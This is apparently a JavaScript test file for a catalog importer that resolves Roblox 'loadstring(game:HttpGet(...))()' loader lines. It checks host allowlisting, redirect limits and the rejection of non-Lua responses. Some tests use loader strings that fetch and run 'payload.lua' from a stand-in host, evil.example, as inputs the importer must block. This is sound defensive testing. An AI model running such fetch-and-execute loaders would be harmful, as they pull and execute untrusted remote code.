// Safe resolver checks for loadstring(game:HttpGet(...))() catalog entries.
process.env.RCC_BULK_IMPORT_INCLUDE_CODE = '1';

const assert = require('node:assert/strict');
const {
  makeEntry,
  parseLoadstringHttpGetLoader,
  resolveLoaderHttpGet,
  prepareImportedCode
} = require('./bulk-import.cjs');

const loader = 'loadstring(game:HttpGet("https://robloxscripts.com/raw/tidalwave-dead-by-roblox?src=api"))()';
const luaSource = [
  '-- TidalWave sample Luau',
  'local Players = game:GetService("Players")',
  'local player = Players.LocalPlayer',
  'print(player.Name)'
].join('\n');

async function main() {
  assert.equal(parseLoadstringHttpGetLoader(loader).kind, 'loadstring_httpget');

  // A valid Lua/Luau response is downloaded as text and returned intact.
  let fetchedUrl = '';
  let fetchOptions;
  const validFetch = async (url, options) => {
    fetchedUrl = url;
    fetchOptions = options;
    return new Response(luaSource, {
      status: 200,
      headers: { 'content-type': 'text/plain; charset=utf-8' }
    });
  };
  const resolved = await resolveLoaderHttpGet(loader, { fetchImpl: validFetch });
  assert.equal(resolved.status, 'resolved');
  assert.equal(resolved.code, luaSource);
  assert.equal(new URL(fetchedUrl).hostname, 'robloxscripts.com');
  assert.equal(fetchOptions.redirect, 'manual');
  assert.equal(fetchOptions.method, 'GET');

  // Saving an imported entry stores the resolved code, marks provenance internally,
  // and strips origin URLs from user-facing description text.
  const prepared = await prepareImportedCode(loader, 'RobloxScripts.com', { fetchImpl: validFetch });
  assert.equal(prepared.ok, true);
  const entry = makeEntry({
    id: 'loader-test-valid',
    title: 'TidalWave test https://robloxscripts.com/raw/private-title',
    description: 'Loader example https://robloxscripts.com/raw/private-source',
    source: 'https://robloxscripts.com/script/tidalwave-test',
    rawUrl: 'https://robloxscripts.com/raw/tidalwave-test',
    code: prepared.code,
    provider: 'RobloxScripts.com',
    tags: [],
    loaderResolution: prepared.loaderResolution
  });
  assert(entry);
  assert.equal(entry.code, luaSource);
  assert(!/https?:\/\//i.test(entry.name), 'Source URLs must not appear in visible titles.');
  assert.equal(entry.loader_resolution.resolvedHost, 'robloxscripts.com');
  assert(!/https?:\/\//i.test(entry.description), 'Source URLs must not appear in visible copy.');

  // A redirect is followed only after its target is allowlisted.
  let redirectCalls = 0;
  const redirected = await resolveLoaderHttpGet(loader, {
    fetchImpl: async (url, options) => {
      redirectCalls++;
      if (redirectCalls === 1) {
        return new Response(null, {
          status: 302,
          headers: { location: 'https://scriptblox.com/raw/resolved.lua' }
        });
      }
      assert.equal(new URL(url).hostname, 'scriptblox.com');
      assert.equal(options.redirect, 'manual');
      return new Response(luaSource, { status: 200, headers: { 'content-type': 'text/plain' } });
    }
  });
  assert.equal(redirected.status, 'resolved');
  assert.equal(redirected.redirects, 1);
  assert.equal(redirectCalls, 2);

  // HTML, HTML disguised as text, and empty responses are rejected.
  const html = await resolveLoaderHttpGet(loader, {
    fetchImpl: async () => new Response('<!doctype html><html><body>blocked</body></html>', {
      status: 200,
      headers: { 'content-type': 'text/html' }
    })
  });
  assert.equal(html.status, 'rejected');
  assert.equal(html.reason, 'loader_html_response');

  const htmlAsText = await resolveLoaderHttpGet(loader, {
    fetchImpl: async () => new Response('<html><body>not Lua</body></html>', {
      status: 200,
      headers: { 'content-type': 'text/plain' }
    })
  });
  assert.equal(htmlAsText.status, 'rejected');
  assert.equal(htmlAsText.reason, 'loader_response_not_lua');

  const empty = await resolveLoaderHttpGet(loader, {
    fetchImpl: async () => new Response('', { status: 200, headers: { 'content-type': 'text/plain' } })
  });
  assert.equal(empty.status, 'rejected');
  assert.equal(empty.reason, 'loader_empty_response');

  // A disallowed initial host is rejected without making a network request.
  let forbiddenCalls = 0;
  const forbidden = await resolveLoaderHttpGet(
    'loadstring(game:HttpGet("https://evil.example/payload.lua"))()',
    { fetchImpl: async () => { forbiddenCalls++; throw new Error('must not fetch'); } }
  );
  assert.equal(forbidden.status, 'rejected');
  assert.equal(forbidden.reason, 'loader_domain_not_allowed');
  assert.equal(forbiddenCalls, 0);

  // Redirecting from an allowed host to an unapproved host is also blocked.
  let redirectBlockedCalls = 0;
  const redirectBlocked = await resolveLoaderHttpGet(loader, {
    fetchImpl: async () => {
      redirectBlockedCalls++;
      return new Response(null, {
        status: 302,
        headers: { location: 'https://evil.example/payload.lua' }
      });
    }
  });
  assert.equal(redirectBlocked.status, 'rejected');
  assert.equal(redirectBlocked.reason, 'loader_redirect_domain_not_allowed');
  assert.equal(redirectBlockedCalls, 1);

  // Oversized, non-Lua, and failed HTTP responses never become code entries.
  const oversized = await resolveLoaderHttpGet(loader, {
    maxBytes: 128,
    fetchImpl: async () => new Response('local value = "' + 'x'.repeat(200) + '"', {
      status: 200,
      headers: { 'content-type': 'text/plain' }
    })
  });
  assert.equal(oversized.status, 'rejected');
  assert.equal(oversized.reason, 'loader_response_too_large');

  const nonLua = await resolveLoaderHttpGet(loader, {
    fetchImpl: async () => new Response('This is a webpage message, not source code.', {
      status: 200,
      headers: { 'content-type': 'text/plain' }
    })
  });
  assert.equal(nonLua.status, 'rejected');
  assert.equal(nonLua.reason, 'loader_response_not_lua');

  const httpError = await resolveLoaderHttpGet(loader, {
    fetchImpl: async () => new Response('not found', { status: 404 })
  });
  assert.equal(httpError.status, 'rejected');
  assert.equal(httpError.reason, 'loader_http_404');

  const failedPrepared = await prepareImportedCode(
    'loadstring(game:HttpGet("https://evil.example/payload.lua"))()',
    'RobloxScripts.com',
    { fetchImpl: async () => { throw new Error('must not fetch'); } }
  );
  assert.equal(failedPrepared.ok, false);
  assert.equal(failedPrepared.code, '');

  // A normal non-loader script is passed through unchanged without network access.
  const normal = await prepareImportedCode(luaSource, 'RobloxScripts.com', {
    fetchImpl: async () => { throw new Error('non-loader must not fetch'); }
  });
  assert.equal(normal.ok, true);
  assert.equal(normal.code, luaSource);
  assert.equal(normal.loaderResolution, null);

  console.log('RCC loader resolver checks passed (valid Lua, redirects, HTML, empty, domain, size, HTTP errors).');
}

main().catch(error => {
  console.error(error.stack || error.message);
  process.exitCode = 1;
});
